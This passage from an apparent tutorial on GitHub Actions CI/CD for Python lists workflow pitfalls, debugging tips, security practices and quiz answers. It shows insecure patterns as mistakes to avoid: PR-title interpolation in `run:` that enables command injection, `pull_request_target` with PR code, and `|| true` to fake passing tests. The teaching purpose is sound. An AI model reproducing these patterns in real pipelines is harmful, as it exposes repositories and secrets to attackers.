| tests only on your own Python version | a dependency without support for an older version goes unnoticed | a matrix with the lowest and highest supported versions |
| `${{ github.event.* }}` straight in `run:` | command injection through a PR title or branch name | through `env:` and `"$VAR"` |
| `pull_request_target` + `checkout` of the PR's code | foreign code with secrets and write permissions | `pull_request` for checks |
| `permissions` not set | token permissions follow the repository setting, write access in old ones | `contents: read` for the whole workflow |
| `python-version: 3.10` without quotes | Python 3.1 is set up, or an error | `"3.10"` |
| a job depends on a skipped job | it is skipped too, and the deployment did not happen | depend on what has really run |
| an artifact `path` relative to `working-directory` | `No files were found` | a path from the repository root |
| the same artifact name in a matrix | a conflict on upload | a name with `matrix.*` |
| deploying by the `latest` tag | the server gets a different image from the one that was checked | the digest from `outputs` |
| gitleaks after the default `actions/checkout` | only the last commit is checked, a secret in the history is not found | `fetch-depth: 0` |
| checking the lock by generating into a new file | it fails with every new release on PyPI | generate into the same `-o requirements.lock` and `git diff --exit-code` |
| `cancel-in-progress: true` for deployment | a deployment cut off in the middle | `false` for deployment, `true` for PR checks |
| a test made "green" with <code>&#124;&#124; true</code> | CI checks nothing | [step 12: green CI that checks nothing](../tutorials/12_ci_cd/what_to_check.md#or-true) |

## Debugging { #debugging }

| Symptom | What to do |
|---|---|
| the workflow did not start | `on`, `branches`, `paths`; the Actions tab shows a file parsing error |
| a job is "Skipped" | its `if`, or a skipped `needs`; look at the run graph |
| an expression error or an empty value | `actionlint`; a step `run: echo '${{ toJSON(matrix) }}'` (only for non-secret contexts) |
| a test fails only in CI | a different Python or dependency version, a missing service; reproduce it in a clean container, as `ci_by_hand.py` does: `docker run --rm -v "$PWD":/w -w /w python:3.11-slim …` |
| `No matching distribution found` on only one Python version | the package's `requires_python` is higher than that version: check on PyPI or raise the lowest version of the matrix |
| the cache is not restored | the key has changed: look for `Cache restored from key` / `Cache not found` in the step log |
| details of the execution | Re-run jobs → "Enable debug logging" (`ACTIONS_STEP_DEBUG`) |
| `Resource not accessible by integration` | the token lacks a permission in `permissions` |

## Security { #security }

- **Least privilege**: `contents: read` by default, write access for a particular job and only where the code has already been checked (a push to `main`, a tag).
- **Secrets go into Secrets or an environment**, never into a file. There are no secrets for a PR from a fork, and that is right.
- **Event data through `env:`.** The PR title, the branch name, the comment text are set from outside.
- **Third-party actions by SHA.** Check who the author of an action is and what it does with the token.
- **Dependencies from a lock with hashes**, checked for known vulnerabilities before publishing; the git history checked for secrets ([supply chain](#supply-chain)).
- **Deployment through an environment with rules**: reviewers, allowed branches, its own secrets.
- **CI's access to the server is a separate key** with minimal rights (only `docker compose pull && up`), not the administrator's personal key.

## Questions { #questions }

1. What error did `ci_by_hand.py` find on Python 3.10, and why is it not visible on a laptop with a newer Python?
2. What does "CI by hand" lack, even if the script works?
3. How does `pull_request` differ from `pull_request_target` in terms of security?
4. How do you pass the image digest from the `image` job to the deployment job?
5. Why does `deploy-production` depend on `image` and not on `deploy-staging`?
6. How many jobs does the example's matrix give, and why did `include` with `python: "3.14"` add a new one?
7. How does a cache differ from an artifact?
8. Why is `run: echo "${{ github.event.pull_request.title }}"` dangerous, and what is the right way?
9. What does `environment: production` give beyond an ordinary job?
10. Why `cancel-in-progress: false` for deployment?
11. Which two mistakes in `broken.yml` will GitHub not show?

??? success "Answers"

    1. `pip` could not install `httpx2>=2.16`: the package requires Python ≥ 3.11. On a newer Python it installs, so the error is visible only on the lowest version.
    2. You have to remember to run it; the result is not visible in the PR; it is slow and sequential; there are no services, build, publishing or safe secret storage; a laptop is not a completely clean machine.
    3. `pull_request` runs the PR's code with a limited token and without secrets (for forks); `pull_request_target` runs with the full permissions and secrets of the target branch, so running the PR's code in it is dangerous.
    4. The job's `outputs` (`digest: ${{ steps.build.outputs.digest }}`) and `needs.image.outputs.digest` in the dependent job.
    5. On a tag, staging is skipped, and a skipped `needs` also skips the dependent job: production would never be deployed.
    6. Three: 2 × 1 from the product and one more, because `python: "3.14"` would change an existing value, so `include` adds a new combination.
    7. A cache speeds up later runs and can be evicted; an artifact is a result of this run with a guaranteed retention period.
    8. The expression is substituted into the script text before the shell starts: the title becomes code. The right way is `env: TITLE: ${{ … }}` and `"$TITLE"`.
    9. Protection rules (reviewers, branches), its own secrets, a history of deployments and a `url`.
    10. A deployment cut off in the middle leaves the server in an unknown state; the next one must wait.
    11. `matrix.pyhton` (an empty string, so the default Python) and the PR title in `run:` (injection).

## What's next { #next }

[Microservices vs Monolith: When to Split a Python App](microservices.md): CI has built the image of one application; when there should be several such applications, and what you will have to pay for that.

## Reference { #reference }

- **CI** is checks of every change on a clean machine; **CD** is an artifact (image) from the checked commit and its delivery by digest.
- **Workflow** = `on:` events + a job graph (`needs`, `if`); each job is a clean machine; data between jobs goes through `outputs` or artifacts.
- **Matrix**: the product + `include`/`exclude`; the lowest and highest versions; `fail-fast: false`; versions as strings.
- **`services`**: a container next to the job, the address `localhost:port`, a healthcheck in `options`.
- **Cache**: a key from a hash of files; **artifact**: a result of a run, with `if: always()`.
- **Security**: `pull_request` for checks; event data through `env:`; minimal `permissions`; third-party actions by SHA.
- **Deployment**: an environment with reviewers, `concurrency` with `cancel-in-progress: false`.
- **Supply chain**: a lock in sync, `pip-audit`, gitleaks with `fetch-depth: 0`.
- **Before the push**: `actionlint`.

**Sources:** GitHub Docs — [Workflow syntax for GitHub Actions](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax) (sections "jobs.<job_id>.needs", "jobs.<job_id>.outputs", "jobs.<job_id>.strategy.matrix", "jobs.<job_id>.services", "concurrency"), [Events that trigger workflows](https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows), [Dependency caching](https://docs.github.com/en/actions/reference/workflows-and-actions/dependency-caching), [Store and share data with workflow artifacts](https://docs.github.com/en/actions/tutorials/store-and-share-data), [Managing environments for deployment](https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments), [Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use); Docker — [Cache management with GitHub Actions](https://docs.docker.com/build/ci/github-actions/cache/), [docker/metadata-action](https://github.com/docker/metadata-action); [actionlint](https://github.com/rhysd/actionlint).
